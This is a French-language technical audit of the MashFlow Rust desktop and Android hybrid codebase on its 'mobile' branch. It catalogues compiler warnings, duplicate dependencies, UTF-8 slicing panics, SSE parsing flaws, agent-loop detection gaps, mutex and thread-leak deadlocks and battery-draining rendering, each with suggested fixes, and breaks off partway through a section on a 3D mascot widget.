# AUDIT ARCHITECTURAL & TECHNIQUE EXHAUSTIF — MASHFLOW (`mobile`)

**Date de l'audit** : Avril 2026  
**Branche analysée** : `mobile` (`HEAD -> e94f824`, synchronisée avec `origin/mobile` et `main`, version Desktop `1.0.24` / Mobile `1.0.10`)  
**Périmètre** : Intégralité du workspace Rust (`Cargo.toml`, `crates/openhands-types`, `crates/canvas-desktop`), crates web historiques (`legacy-web/canvas-server`, `legacy-web/canvas-app`, `legacy-web/xtask`) et pile mobile hybride (`mobile/android`, `mobile/app`, `mobile/bridge`, `mobile/agent`).

---

## PHASE 0 : SYNTHÈSE DE L'EXPLORATION ET DE L'ANALYSE STATIQUE

### 0.1 État Git & Historique de la branche `mobile`
- **Commit courant** : `e94f824` (*"Bump desktop to 1.0.24 and mobile to 1.0.10; fix tool call loops and UI"*) — aligné à l'identique entre `mobile`, `origin/mobile`, `main` et `origin/main`.
- **15 derniers commits inspectés** :
  - `e94f824` Bump desktop to 1.0.24 and mobile to 1.0.10; fix tool call loops and UI
  - `90cb632` Trigger mobile release build for v1.0.9
  - `5df53fb` Release v1.0.23 (PC) and v1.0.9 (Mobile) with full feature parity and bug fixes
  - `be3da12` Fix Android compile error: rename dup variable in AssetServer
  - `6b70058` Comprehensive fix & improvement pass across PC and Mobile
  - `93bc55c` Add diagnostic tooling and WebView error capture for white screen debug
  - `3584f99` Fix mobile app white screen on startup
  - `de408f3` Bump mobile version to 1.0.8 and trigger APK build
  - `4bd4d9d` Fix APK install fails and false update notification after update
  - `cf40ff8` Bump mobile version to 1.0.7 — trigger APK build with new icon
  - `aa29909` Replace mobile app icon with official MashFlow logo
  - `6a4e5fd` Make update toast clickable to navigate to settings update section
  - `364e6f8` Bump mobile version to 1.0.6 and trigger APK build
  - `c7c025a` Overhaul mobile update UX: progress bar, version clarity, auto-install
  - `be4526c` Fix mobile APK self-update installation failure

### 0.2 Cartographie Complète du Workspace et des Fichiers Sources
| Sous-système | Chemin | Rôle & Constat Architectural |
| :--- | :--- | :--- |
| **Workspace Racine** | `Cargo.toml` | Membres actifs : `crates/openhands-types`, `crates/canvas-desktop`. Exclut `legacy-web/*`. Aucun profil `[profile.release]` optimisé pour mobile (`lto`, `codegen-units`, `panic = "abort"`, `strip`). |
| **Types Partagés** | `crates/openhands-types/src/{lib,conversation,event,model,settings}.rs` | Modèles de données `Conversation`, `OpenHandsEvent`, `ToolCall`, `StepStatus`, `ModelEntry`, `AppSettings`. Dépend uniquement de `serde`, `serde_json`, `chrono`, `uuid`. |
| **Harnais & UI Rust** | `crates/canvas-desktop/src/main.rs` + 19 modules (~31 500 lignes de Rust) | Application native `eframe`/`egui` (`MashFlowApp`) intégrant le moteur agentique (`engine.rs`), le client LLM SSE (`llm.rs`), 30+ outils (`tools.rs`), le gestionnaire MCP (`mcp.rs`), le navigateur intégré (`browser.rs`), la revue de code AST/heuristique (`code_review.rs`), la persistance JSON (`store.rs`), les fournisseurs & OAuth (`providers.rs`), GitHub (`github.rs`), la mascotte 3D SDF (`flowy.rs`), la voix (`speech.rs`) et l'auto-updater (`updater.rs`). |
| **Pile Mobile Android** | `mobile/android/src/com/novatool/mashflow/{MainActivity,AssetServer,ApkProvider}.java` + `mobile/app/js/lib/{ai,native,pc-client,state,updater}.js` | Wrapper Android `WebView` + serveur HTTP local (`127.0.0.1:18923`) + `@JavascriptInterface NativeBridge`. **Le harnais Rust n'est pas compilé en bibliothèque native JNI/UniFFI (`cdylib`) pour Android/iOS** : l'application mobile réimplémente en JavaScript (`ai.js`) une boucle LLM simplifiée sans accès au moteur Rust local (`engine.rs`/`tools.rs`). |
| **Pont PC & Agent CI** | `mobile/bridge/bridge.py`, `mobile/agent/run.mjs` | Pont HTTP/WebSocket Python (`18924`) réservé à Windows (`APPDATA`) lisant les fichiers de `store.rs` sur disque ; agent Node.js (`run.mjs`) exécuté via GitHub Actions (`agent-task.yml`) avec seulement 4 outils GitHub REST. |
| **Crates Web Héritées** | `legacy-web/{canvas-app,canvas-server,xtask}` | Ancienne interface Dioxus/WASM + serveur Axum (`canvas-server`). Exclues du workspace mais toujours compilables via `--manifest-path`. |

### 0.3 Résultats Compilateur, Clippy & Arbre de Dépendances
1. **`cargo check --workspace --all-targets --all-features`** :
   - Compilation réussie (`exit code 0`), mais génère **39 avertissements (`warnings`)** dans `canvas-desktop` (`dead_code`, `unused_mut`, `unused_assignments`, `deprecated`).
2. **`cargo clippy --workspace --all-targets --all-features -- -W clippy::all -W clippy::pedantic -W dead_code -W unused_imports`** :
   - **`openhands-types`** : **7 warnings** (`missing_errors_doc`, `return_self_not_must_use`, `must_use_candidate`).
   - **`canvas-desktop`** : **964 warnings** sur la cible binaire (**983 warnings** sur la cible de test), incluant des conversions entières avec troncature/perte de signe (`cast_possible_truncation`, `cast_sign_loss`, `cast_precision_loss`), des fonctions dépassant plusieurs centaines de lignes (`too_many_lines`), des passages par valeur inutiles (`needless_pass_by_value`), et des `unwrap`/`expect` implicites.
   - **`legacy-web/canvas-server`** : **53 warnings** (`collapsible_if`, `manual_strip`, `format_push_string`, etc.).
3. **`cargo tree --duplicates`** :
   - **17 familles de crates dupliquées** en différentes versions majeures/mineures dans le même binaire :
     - `rustix` (`v0.38.44` vs `v1.1.5`), `smithay-client-toolkit` (`v0.19.2` vs `v0.20.0`), `calloop` (`v0.13.0` vs `v0.14.5`)
     - `syn` (`v2.0.119` vs `v3.0.9`)
     - `thiserror` (`v1.0.69` vs `v2.0.21`)
     - `getrandom` (`v0.2.17` vs `v0.3.4` vs `v0.4.3`) & `rand` (`v0.8.8` vs `v0.9.5`)
     - `tungstenite` / `tokio-tungstenite` (`v0.26.2` vs `v0.29.0`)
     - `hashbrown` (`v0.15.5` vs `v0.16.1` vs `v0.17.1`), `phf` (`v0.11.3` vs `v0.14.0`)
     - `base64` (`v0.22.1` vs `v0.23.1`), `miniz_oxide` (`v0.8.9` vs `v0.9.1`), `png` (`v0.17.16` vs `v0.18.1`)
     - `bitflags` (`v1.3.2` vs `v2.13.2`), `pollster` (`v0.4.0` vs `v1.0.1`), `kurbo` (`v0.11.3` vs `v0.13.1`).

---

## PARTIE 1 : AUDIT TECHNIQUE EXHAUSTIF (BUGS, PROBLÈMES, CODE MORT)

### 1. Bugs Logiques & Crashs Potentiels (Panics, Flux SSE & Boucles d'Agent)

#### 1.1 Découpage d'octets UTF-8 non sécurisé sur `git status --porcelain=v1`
- **Sévérité** : **`[SÉVÉRITÉ : CRITIQUE]`**
- **Emplacement** : `crates/canvas-desktop/src/github.rs:749-750`
- **Explication précise** :
  Dans `git_status_files`, chaque ligne retournée par `git status --porcelain=v1 -uall` est découpée directement par index d'octets :
  ```rust
  if line.len() < 4 { continue; }
  let xy = &line[..2];
  let raw_path = line[3..].trim();
  ```
  En Rust, l'indexation `&line[..2]` et `&line[3..]` panique immédiatement (`byte index 2 is not a char boundary`) si les premiers octets contiennent un caractère UTF-8 multi-octets (par exemple un message d'erreur/avertissement Git localisé sur `stdout`, un sous-module avec préfixe particulier ou une sortie inattendue).
- **Correctif recommandé** :
  Vérifier explicitement les frontières de caractères UTF-8 ou utiliser `.get(..2)` et `.get(3..)` :
  ```rust
  let ( Some(xy), Some(rest) ) = (line.get(..2), line.get(3..)) else {
      continue;
  };
  let raw_path = rest.trim();
  ```

#### 1.2 Panic `slice index out of bounds` / `char boundary` lors de l'analyse des hunks Git (`extract_diff_hunk_symbols`)
- **Sévérité** : **`[SÉVÉRITÉ : HAUTE]`**
- **Emplacement** : `crates/canvas-desktop/src/github.rs:809-812`
- **Explication précise** :
  Dans `extract_diff_hunk_symbols`, le code extrait la signature après le second marqueur `@@` d'un en-tête de hunk diff :
  ```rust
  if let Some(after) = line.strip_prefix("@@").and_then(|s| s.split("@@").nth(1)) {
      let ctx = line[after.len() + line.find("@@").unwrap_or(0)..]
          .trim()
          .to_string();
      let _ = ctx;
  ```
  Non seulement `ctx` est immédiatement jeté (`let _ = ctx;`), mais le calcul d'indice `after.len() + line.find("@@").unwrap_or(0)` est mathématiquement faux : `line.find("@@")` vaut toujours `0` (puisque la ligne commence par `"@@"`), et `after.len()` est la longueur de la sous-chaîne *à la fin* de `line`. Si `after` contient des caractères UTF-8 multi-octets (ex: commentaire ou identifiant Unicode dans le contexte de fonction Git), l'offset `after.len()` à partir du début de `line` tombe au milieu d'un point de code UTF-8 dans la ligne et provoque un **panic** immédiat lors de l'ouverture de l'onglet Git ou de la génération de message de commit !
- **Correctif recommandé** :
  Supprimer complètement les lignes `810-812` (`let ctx = ...; let _ = ctx;`) puisque `after.trim()` à la ligne `813` contient déjà exactement la portion de ligne située après le second `@@`.

#### 1.3 Lecture SSE sans limite de taille de ligne (`read_line`) ni résilience UTF-8 partielle
- **Sévérité** : **`[SÉVÉRITÉ : HAUTE]`**
- **Emplacement** : `crates/canvas-desktop/src/llm.rs:1158-1179` (`read_sse_lines`)
- **Explication précise** :
  `read_sse_lines` lit le flux HTTP en utilisant `BufReader::new(resp).read_line(&mut line)` dans une boucle `loop`. Cela pose deux problèmes majeurs :
  1. **Risque d'OOM (Out-Of-Memory)** : Si un serveur LLM compatible OpenAI, un proxy d'entreprise ou un modèle local renvoie un flux JSON géant sur une seule ligne sans `\n` (ou un flux binaire par erreur de routage), `read_line` alloue dans `line` jusqu'à épuisement total de la RAM.
  2. **Arrêt brutal sur octet UTF-8 invalide** : `BufRead::read_line` retourne `Err(ErrorKind::InvalidData)` dès qu'un seul octet non-UTF-8 apparaît (ex: proxy coupant un caractère multi-octets lors d'un chunk d'erreur), ce qui interrompt immédiatement la boucle `while reader.read_line(&mut line).unwrap_or(0) > 0` avec `unwrap_or(0)` et tronque silencieusement la réponse du modèle sans remonter d'erreur !
- **Correctif recommandé** :
  Utiliser un lecteur borné par octets (`read_until(b'\n', &mut buf)` couplé à `.take(MAX_SSE_LINE_BYTES)` ex: 2 Mio) et décoder via `String::from_utf8_lossy(&buf)`, tout en propageant explicitement les erreurs réseau (`Err(e)`) au lieu de les masquer par `.unwrap_or(0)`.

#### 1.4 Corruption silencieuse des arguments d'outils en streaming (`{"raw": ...}`) déclenchant des boucles d'erreur LLM
- **Sévérité** : **`[SÉVÉRITÉ : HAUTE]`**
- **Emplacement** : `crates/canvas-desktop/src/llm.rs:1254-1258`, `crates/canvas-desktop/src/llm.rs:1350-1356` et `mobile/app/js/lib/ai.js:244-248`
- **Explication précise** :
  Lors du streaming SSE OpenAI (`llm.rs:1255`) ou Anthropic (`llm.rs:1352`), les fragments d'arguments d'outils (`function.arguments` / `input_json_delta`) sont concaténés dans `args_str`. Lorsque le flux se termine, le code parse le JSON ainsi :
  ```rust
  let arguments = serde_json::from_str(&args_str)
      .unwrap_or_else(|_| json!({ "raw": args_str }));
  ```
  (Et côté mobile dans `ai.js:246` : `try { parsedArgs = JSON.parse(tc.arguments); } catch { parsedArgs = {}; }`).
  Si le flux SSE est interrompu prématurément (timeout proxy, limite `max_tokens` atteinte au milieu d'un appel `write_file` ou `edit_file`), `arguments` devient `{"raw": "{\"path\":\"src/main.rs\",\"content\":\"..."}` (ou `{}` sur mobile). Le moteur (`engine.rs:1633`) exécute quand même l'outil ! Pour `list_files` ou `git_status`, où `path` est optionnel (`unwrap_or(".")`), l'outil s'exécute sur le mauvais répertoire sans prévenir ; pour `write_file`, il échoue avec `"missing 'path'"`, poussant le LLM à réessayer en boucle le même appel trop long qui sera à nouveau tronqué par `max_tokens`.
- **Correctif recommandé** :
  Vérifier `finish_reason == "length"` / `stop_reason == "max_tokens"` et retourner une erreur explicite d'outil (`ToolResult::error("Tool call JSON was truncated (invalid JSON syntax or max_tokens reached). Split your write/edit into smaller chunks.")`) sans invoquer `tools::execute` lorsque `serde_json::from_str` échoue sur une chaîne non vide.

#### 1.5 Détection de boucle d'agent contournable par oscillation ABAB (`repeat_streak`)
- **Sévérité** : **`[SÉVÉRITÉ : HAUTE]`**
- **Emplacement** : `crates/canvas-desktop/src/engine.rs:1487-1536`
- **Explication précise** :
  Le moteur autorise jusqu'à `MAX_STEPS = 250` tours d'outils par requête (`engine.rs:1487`). Le garde-fou anti-boucle (`last_signature` / `repeat_streak` aux lignes `1488-1536`) ne compare l'étape courante qu'avec l'étape **immédiatement précédente** (`step - 1`) :
  ```rust
  if last_signature.as_deref() == Some(step_sig.as_str()) {
      repeat_streak += 1;
  } else {
      last_signature = Some(step_sig);
      repeat_streak = 1;
  }
  ```
  Or, lorsqu'un agent IA est bloqué, son comportement le plus fréquent est l'**oscillation de période 2 ou 3** (ex: `read_file("a.rs")` → `grep("foo")` → `read_file("a.rs")` → `grep("foo")`, ou `edit_file` qui échoue suivi de `read_file` puis du même `edit_file`). Dans ce cas, `repeat_streak` reste perpétuellement égal à `1`, et l'agent boucle pendant **250 étapes**, consommant des millions de tokens et vidant la batterie.
- **Correctif recommandé** :
  Maintenir un historique glissant (`VecDeque<u64>` des hachages `u64` des 16 dernières étapes + un compteur de fréquence `HashMap<u64, u8>`) pour détecter :
  1. Toute signature apparaissant $\ge 4$ fois sur une fenêtre de 12 étapes (cycles ABAB / ABCABC).
  2. Trois étapes consécutives où *tous* les appels d'outils retournent `is_error == true`.

#### 1.6 Recompilation systématique de `Regex::new(...).unwrap()` dans le moteur HTML du navigateur
- **Sévérité** : **`[SÉVÉRITÉ : MOYENNE]`**
- **Emplacement** : `crates/canvas-desktop/src/browser.rs:635`, `736`, `745`, `757`
- **Explication précise** :
  Les fonctions `extract_attr` (`L635`), `strip_tags` (`L736`) et `parse_and_layout_html` (`L745`, `L757`) appellent `Regex::new(...).unwrap()` à chaque invocation (donc des centaines de fois par page HTML analysée). Outre l'utilisation de `.unwrap()`, dans `extract_attr(tag_html: &str, attr_name: &str)` (`L634-635`), `attr_name` est interpolé dans `format!(r#"(?i){}\s*=\s*["']([^"']*)["']"#, regex::escape(attr_name))` et compilé à la volée pour chaque balise `<a>`, `<img>`, `<input>`, `<button>`.
- **Correctif recommandé** :
  Pré-compiler toutes les expressions régulières statiques (`href`, `src`, `alt`, `placeholder`, `value`, `type`, `name`, `id`, `role`, `aria-label`, `strip_tags`, `re_Cleaning`, `re_tokens`) via `std::sync::LazyLock<Regex>`.

#### 1.7 Risque de débordement d'entier (`usize` overflow) sur l'analyse d'en-tête PE et `.unwrap()` dans l'Updater
- **Sévérité** : **`[SÉVÉRITÉ : MOYENNE]`**
- **Emplacement** : `crates/canvas-desktop/src/updater.rs:534` et `crates/canvas-desktop/src/updater.rs:985`
- **Explication précise** :
  - À la ligne `534` : `let (asset_name, download_url, size_bytes, sha256) = release_artifact.unwrap();` utilise `.unwrap()` après un `if release_artifact.is_none()` distant de 20 lignes au lieu d'un `if let Some(...)` idiomatique.
  - À la ligne `985` : dans `validate_pe_executable`, `let pe_offset = u32::from_le_bytes(...) as usize; if pe_offset < 0x40 || pe_offset + 26 > bytes.len()`. Sur une cible 32 bits (`armv7-linux-androideabi` ou `i686`), si un fichier corrompu contient `e_lfanew = 0xFFFF_FFF0`, `pe_offset + 26` déborde (`integer overflow` → panic en debug, wrap-around en release suivi d'un panic d'indexation à `bytes[pe_offset..pe_offset + 4]`).
- **Correctif recommandé** :
  Utiliser `pe_offset.checked_add(26).is_none_or(|end| end > bytes.len())` et remplacer `release_artifact.unwrap()` par un pattern matching `match release_artifact`.

#### 1.8 Multiples `.unwrap()` / `panic!()` dans `legacy-web/canvas-server`
- **Sévérité** : **`[SÉVÉRITÉ : MOYENNE]`**
- **Emplacement** : `legacy-web/canvas-server/src/main.rs:76, 217`, `proxy.rs:44, 69`, `static_files.rs:49, 133, 250, 309, 322, 349`, `mock/mod.rs:99, 111, 118, 137, 226, 246-248`
- **Explication précise** :
  Le serveur Axum `canvas-server` utilise `.unwrap()` dans ses gestionnaires de requêtes HTTP (`HeaderValue::from_str(&content_type).unwrap()`, `Response::builder()...unwrap()`, `DateTime::from_timestamp_millis(...).unwrap()`), permettant à une requête HTTP malformée de faire paniquer le worker Tokio traitant la requête.
- **Correctif recommandé** :
  Remplacer ces `.unwrap()` par des conversions faillibles retournant `StatusCode::INTERNAL_SERVER_ERROR` ou `StatusCode::BAD_REQUEST`.

---

### 2. Problèmes de Concurrence, Async & Mémoire

#### 2.1 Gel complet du thread UI (`egui`) pendant 20 à 25 secondes via le `Mutex<NativeBrowserEngine>` global
- **Sévérité** : **`[SÉVÉRITÉ : CRITIQUE]`**
- **Emplacement** : `crates/canvas-desktop/src/browser.rs:182-214`, `431`, `1484-1607` et `crates/canvas-desktop/src/app/mod.rs:6483`
- **Explication précise** :
  `browser.rs` stocke l'état du navigateur dans un singleton global protégé par un `std::sync::Mutex` :
  ```rust
  static ENGINE: OnceLock<Mutex<NativeBrowserEngine>> = OnceLock::new();
  ```
  Lorsqu'un agent exécute l'outil `browser` sur un thread d'arrière-plan (`execute_browser_tool`, `browser.rs:1484`), il verrouille `engine_lock()` au tout début de la fonction (`let mut eng = engine_lock();`) et **maintient ce verrou pendant toute la durée de la requête réseau HTTP synchrone** (`load_url_into_active` → `client.get(&normalized).send()`, timeout de **20 secondes** à la ligne `431`) ainsi que pendant la capture d'écran externe via `MashFlow.exe --headless-capture` (timeout de **5,5 secondes** à la ligne `161`) !
  Pendant ces 25,5 secondes, dès que le thread UI principal (`eframe`/`egui`) tente d'afficher ou d'interagir avec le panneau navigateur (`ui_new_tab`, `ui_select_tab`, `ui_close_tab`, `ui_navigate_active`, `ui_reload_active` aux lignes `182-214`), il appelle `engine_lock()` et **bloque complètement le thread de rendu UI**, faisant geler toute la fenêtre de l'application ("Ne répond pas" sous Windows / ANR sur Android).
- **Correctif recommandé** :
  Découpler totalement les entrées/sorties réseau et le processus de capture d'écran du verrou d'état :
  1. Effectuer le `reqwest::blocking::Client::get()` et `try_capture_mashflow_shell_screenshot()` **en dehors** du `Mutex<NativeBrowserEngine>`.
  2. Ne verrouiller `ENGINE` que pendant quelques microsecondes pour lire l'URL cible avant l'I/O et pour insérer le `BrowserTab` résultant après l'I/O, ou publier un snapshot immuable `Arc<BrowserSnapshot>` lu sans blocage (`ArcSwap` ou `RwLock::try_read`) par le thread UI.

#### 2.2 Fuite de threads OS et Deadlock permanent sur `McpClient::stdout` lors d'un timeout JSON-RPC
- **Sévérité** : **`[SÉVÉRITÉ : CRITIQUE]`**
- **Emplacement** : `crates/canvas-desktop/src/mcp.rs:553-577` (`McpClient::read_message`)
- **Explication précise** :
  Pour implémenter un timeout sur la lecture `stdout` d'un serveur MCP (`ChildStdout`), `McpClient::read_message` crée un **nouveau thread OS (`std::thread::spawn`) à chaque message JSON-RPC** :
  ```rust
  let stdout = Arc::clone(&self.stdout);
  let (tx, rx) = std::sync::mpsc::channel();
  std::thread::spawn(move || {
      let mut reader = stdout.lock().unwrap_or_else(|e| e.into_inner());
      let mut line = String::new();
      loop {
          line.clear();
          match reader.read_line(&mut line) { ... }
      }
  });
  match rx.recv_timeout(timeout) {
      Ok(res) => res,
      Err(RecvTimeoutError::Timeout) => Err(format!("MCP server '{}' timed out...", self.name)),
  }
  ```
  Lorsque `rx.recv_timeout(timeout)` expire (par exemple après 30s sur un outil lent ou lors d'un `notifications/initialized`), `read_message` rend la main, **mais le thread spawné reste bloqué indéfiniment sur `reader.read_line(&mut line)` tout en détenant le verrou `self.stdout.lock()`** !
  Conséquences :
  1. Tout appel ultérieur à `call_tool` ou `list_tools` sur ce serveur MCP tente d'acquérir `self.stdout.lock()` dans un nouveau thread et **deadlocke à 100 %**.
  2. Si le serveur MCP finit par répondre 1 seconde après le timeout, c'est le thread orphelin qui consomme et jette la ligne JSON-RPC dans son `tx` fermé, désynchronisant définitivement le flux stdio.
- **Correctif recommandé** :
  Dédier **un unique thread lecteur** par `McpClient` (lancé dans `McpClient::spawn` à la ligne `497`) qui lit `ChildStdout` en continu et route les réponses JSON-RPC par `id` vers une table `Mutex<HashMap<u64, mpsc::Sender<Value>>>` (ou migrer vers `tokio::process::Command` avec `tokio::time::timeout`). En cas de timeout critique à l'initialisation, tuer le processus enfant (`child.kill()`), ce qui ferme le pipe `stdout` et termine proprement le thread lecteur.

#### 2.3 Explosion de lectures disque synchrones à 60 FPS dans le thread de rendu UI (`list_subagent_summaries` appelé depuis `eframe::App::ui`)
- **Sévérité** : **`[SÉVÉRITÉ : CRITIQUE]`**
- **Emplacement** : `crates/canvas-desktop/src/app/mod.rs:5492`, `crates/canvas-desktop/src/engine.rs:607-637` et `crates/canvas-desktop/src/store.rs:527-609`
- **Explication précise** :
  Dans `MashFlowApp::ui` (`app/mod.rs:5492`), lorsque la mascotte 3D Flowy est affichée (`self.show_3d_mascot`), le code exécute **à chaque frame de rendu (60 fois par seconde)** :
  ```rust
  let active_subagents = crate::engine::list_subagent_summaries(&conv_id);
  ```
  Or, que fait `engine::list_subagent_summaries` (`engine.rs:607-637`) ?
  1. Il appelle `store::list_conversations()` (`store.rs:527`), qui fait un `fs::read_dir` sur le dossier `conversations/`, ouvre et désérialise le fichier `meta.json` de **chaque conversation existante** sur le disque !
  2. Pour chaque sous-agent de la conversation active, il appelle `store::count_events(&c.id)` (`store.rs:583`, qui fait un `fs::read_dir` sur `conversations/<id>/events/` et parcourt toutes les entrées) **puis** `store::load_events_range` (qui ouvre et parse les 8 derniers fichiers JSON d'événements sur disque) !
  Couplé au fait que `FlowyWidget::show` (`flowy.rs:843, 848`) force un rafraîchissement continu à 60 FPS (`ctx.request_repaint_after(Duration::from_millis(16))`), **l'application effectue des milliers d'appels système `open`/`read`/`close` et de désérialisations `serde_json` par seconde sur le thread UI**, provoquant une saturation I/O disque, des saccades UI et une surconsommation énergétique massive.
- **Correctif recommandé** :
  Ne jamais appeler `store::list_conversations()` ni `engine::list_subagent_summaries()` dans la boucle de rendu `ui()`. Maintenir un cache en mémoire dans `MashFlowApp` (ou dans le registre `active_subagents_registry()` de `engine.rs:529`) mis à jour uniquement lors de la réception d'un `EngineMsg` ou au maximum toutes les 1 000 ms.

#### 2.4 Prolifération de threads OS non bornés (`std::thread::spawn`) alors que `tokio` est compilé mais inutilisé
- **Sévérité** : **`[SÉVÉRITÉ : HAUTE]`**
- **Emplacement** : `crates/canvas-desktop/Cargo.toml:25`, `crates/canvas-desktop/src/engine.rs:480, 845, 957, 1058`, `crates/canvas-desktop/src/app/mod.rs:1120, 1155, 1668, 1915, 2032, 2065, 2097, 2147, 2180, 2238, 2889, 3296, 3833`
- **Explication précise** :
  `crates/canvas-desktop/Cargo.toml` déclare `tokio = { version = "1", features = ["rt-multi-thread", "macros", "net", "sync", "time", "fs"] }`, mais **aucun runtime Tokio n'est démarré dans `canvas-desktop`**. Toute la concurrence repose sur `std::thread::spawn` :
  - Jusqu'à `MAX_CONCURRENT_SUBAGENTS = 50` threads OS simultanés pour les sous-agents (`engine.rs:641, 845, 1058`).
  - Dans chacun de ces 50 sous-agents, un batch d'outils en lecture seule (`engine.rs:957`) peut spawner N threads OS supplémentaires en parallèle sans limite globale (`thread::spawn` par `ToolCall`).
  - L'UI spawne à la volée des threads OS détachés (sans `JoinHandle` ni annulation) pour `git status`, `git diff`, `git branch`, l'authentification GitHub, la vérification de connectivité des fournisseurs et l'indexation du workspace.
  Sur un appareil mobile (Android/iOS) ou un laptop léger, spawner $50 \times 8 = 400$ threads OS (avec 2 Mio de pile chacun, soit ~800 Mio de mémoire virtuelle réservée) entraîne une contention d'ordonnancement et des risques d'`OutOfMemoryError` (`pthread_create failed`).
- **Correctif recommandé** :
  Unifier l'exécution asynchrone autour d'un `tokio::runtime::Runtime` partagé (ou d'un pool borné avec `tokio::sync::Semaphore` global limitant le nombre total de tâches d'outils et de requêtes HTTP simultanées) et gérer le cycle de vie des tâches via `tokio_util::task::TaskTracker` / `JoinSet` et `CancellationToken`.

#### 2.5 Canal MPSC non borné (`std::sync::mpsc::channel`) entre 50+ producteurs d'agents et le thread UI
- **Sévérité** : **`[SÉVÉRITÉ : HAUTE]`**
- **Emplacement** : `crates/canvas-desktop/src/app/mod.rs:797` et `crates/canvas-desktop/src/engine.rs:1192-1208`
- **Explication précise** :
  Le canal principal `let (tx, rx) = mpsc::channel();` (`app/mod.rs:797`) est non borné. Lorsqu'un agent parent et plusieurs sous-agents streament des tokens (`EngineMsg::Stream` et `EngineMsg::Reasoning` envoyés pour chaque chunk SSE à `engine.rs:1193, 1203`), si la fenêtre est minimisée ou si le thread UI est ralenti, des dizaines de milliers de petits `String` s'accumulent sans aucune contre-pression (*backpressure*), et `poll_messages` (`app/mod.rs:1165`) draine `while let Ok(msg) = self.rx.try_recv()` sans budget de temps par frame, bloquant le rendu UI lors des rafales de messages.
- **Correctif recommandé** :
  Coalescer les chunks de streaming (`Stream` / `Reasoning`) par fenêtre de 16 à 33 ms côté producteur (`engine.rs`) avant envoi, borner le canal ou utiliser un tampon atomique par conversation, et imposer un budget de temps (`Instant::now().elapsed() < Duration::from_millis(8)`) dans `poll_messages`.

#### 2.6 Accumulation illimitée des captures d'écran du navigateur sur le stockage local
- **Sévérité** : **`[SÉVÉRITÉ : HAUTE]`**
- **Emplacement** : `crates/canvas-desktop/src/browser.rs:1197-1208` (`persist_tab_screenshot`)
- **Explication précise** :
  À chaque action de l'outil `browser` (`open`, `click`, `move_mouse`, `scroll`, `type`, `press_key`), `persist_tab_screenshot` écrit un nouveau fichier JPEG `ai-cursor-{timestamp_millis}.jpg` dans `<data_dir>/browser/screenshots/` et ne supprime jamais les anciens fichiers. Sur une session d'automatisation web de quelques centaines d'actions, des milliers de fichiers JPEG s'accumulent sur le stockage flash.
- **Correctif recommandé** :
  Utiliser un anneau borné (ex: conserver uniquement les 20 dernières captures ou écraser `tab-{tab_id}-latest.jpg`) et nettoyer le dossier `browser/screenshots/` au démarrage de l'application.

#### 2.7 Threads orphelins lors de la reconnaissance vocale Windows (`speech.rs`)
- **Sévérité** : **`[SÉVÉRITÉ : MOYENNE]`**
- **Emplacement** : `crates/canvas-desktop/src/speech.rs:189-208` et `374-379`
- **Explication précise** :
  Dans `listen_winrt_continuous` (`L189`), chaque segment vocal spawne un `std::thread::spawn` détaché appelant `op_for_wait.join()` tandis que le thread parent attend sur `rx_wait.recv_timeout(...)`. Dans `listen_powershell_streaming` (`L375`), `let _ = child.kill(); let _ = reader_handle.join();` omet d'appeler `child.wait()` (laissant un processus zombie jusqu'à la fermeture du handle) et peut bloquer indéfiniment sur `reader_handle.join()` si un processus enfant de PowerShell a hérité du descripteur `stdout`.
- **Correctif recommandé** :
  Appeler `let _ = child.wait();` après `child.kill()`, et éviter de bloquer sur `reader_handle.join()` sans timeout.

---

### 3. Spécificités de la Branche `mobile` & FFI

#### 3.1 Absence de pont FFI Rust natif (`JNI` / `UniFFI`) et Schizophrénie Architecturale entre Rust (`crates/`) et Mobile (`mobile/`)
- **Sévérité** : **`[SÉVÉRITÉ : CRITIQUE]`**
- **Emplacement** : `Cargo.toml:1-4`, `crates/canvas-desktop/Cargo.toml:1-54`, `mobile/android/src/com/novatool/mashflow/MainActivity.java:1-664` et `mobile/app/js/lib/ai.js:1-687`
- **Explication précise** :
  Malgré le nom de la branche `mobile`, **aucune crate Rust du workspace n'expose de cible `cdylib`/`staticlib` ni de bindings `jni` ou `uniffi` pour Android/iOS**. L'architecture actuelle est scindée en trois piles incompatibles :
  1. **Pile Rust Desktop (`crates/canvas-desktop`)** : Contient le vrai harnais IA (`engine.rs`, 30+ outils dans `tools.rs`, `mcp.rs`, `code_review.rs`, `skills.rs`, `store.rs`), mais est couplée en dur à `eframe`/`egui` et aux API Win32/PowerShell.
  2. **Pile Mobile WebView (`mobile/android` + `mobile/app/js`)** : Une application Android Java (`MainActivity.java`) hébergeant une WebView servie par un mini-serveur HTTP Java (`AssetServer.java` sur `127.0.0.1:18923`). Lorsqu'elle n'est pas reliée à un PC via Tailscale (`pc-client.js` → `bridge.py`), elle exécute `mobile/app/js/lib/ai.js` directement dans la WebView avec seulement 7 outils GitHub REST distants, sans aucun accès au système de fichiers local, sans moteur de sous-agents, sans compression de contexte avancée et sans validation d'outils.
  3. **Pile Agent GitHub Actions (`mobile/agent/run.mjs`)** : Un script Node.js externe limité à 15 tours et 4 outils basiques (`read_file`, `write_file`, `list_files`, `search_code`), dont le polling toutes les 4 secondes (`ai.js:581`) échoue dès que l'écran du téléphone s'éteint.
- **Correctif recommandé** :
  Extraire le cœur du harnais Rust (`engine.rs`, `llm.rs`, `tools.rs`, `store.rs`, `providers.rs`, `mcp.rs`, `skills.rs`) dans une crate dédiée `crates/mashflow-core` (sans dépendance à `eframe`/`egui`), exposer une interface FFI sécurisée via `uniffi` (ou `jni` avec `std::panic::catch_unwind` à chaque frontière `extern "C"`), et compiler `libmashflow_core.so` (`aarch64-linux-android`, `armv7-linux-androideabi`, `x86_64-linux-android`) pour que l'application mobile exécute le véritable moteur Rust nativement.

#### 3.2 Drain énergétique et thermique extrême : Raymarching SDF 3D sur CPU à 60 FPS continus (`FlowyWidget`)
- **Sévérité** : **`[SÉVÉRITÉ : CRITIQUE]`**
- **Emplacement** : `crates/canvas-desktop/src/flowy.rs:329-555` et `843-848`
- **Explication précise** :
  La mascotte 3D (`FlowyWidget::show`) appelle inconditionnellement à chaque frame :
  ```rust
  ctx.request_repaint_after(std::time::Duration::from_millis(16));
  ```
  aux lignes `843` et `848`, **même lorsque l'application est totalement inactive (`FlowyState::Idle`) et qu'aucun agent ne tourne** !
